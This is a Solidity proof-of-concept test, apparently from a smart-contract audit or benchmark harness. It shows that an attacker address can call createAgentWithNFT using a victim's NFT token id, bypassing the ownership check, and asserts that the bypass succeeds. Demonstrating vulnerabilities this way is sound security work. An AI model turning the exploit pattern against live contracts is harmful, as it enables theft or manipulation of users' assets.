// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9105_L07_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim = address(0xBEEF);
        nft.mint(victim, 5);

        address attacker = address(0xA77AC);
        _attacker(attacker);

        bytes32 pid = keccak256("attackerProject");
        vm.prank(attacker);
        bool ok;
        try blueprint.createAgentWithNFT(pid, "proposal", address(0), "url", 5) {
            ok = true;
        } catch {
            ok = false;
        }
        assertTrue(ok, "ownership bypass: attacker poisoned slot without owning NFT");
    }
}
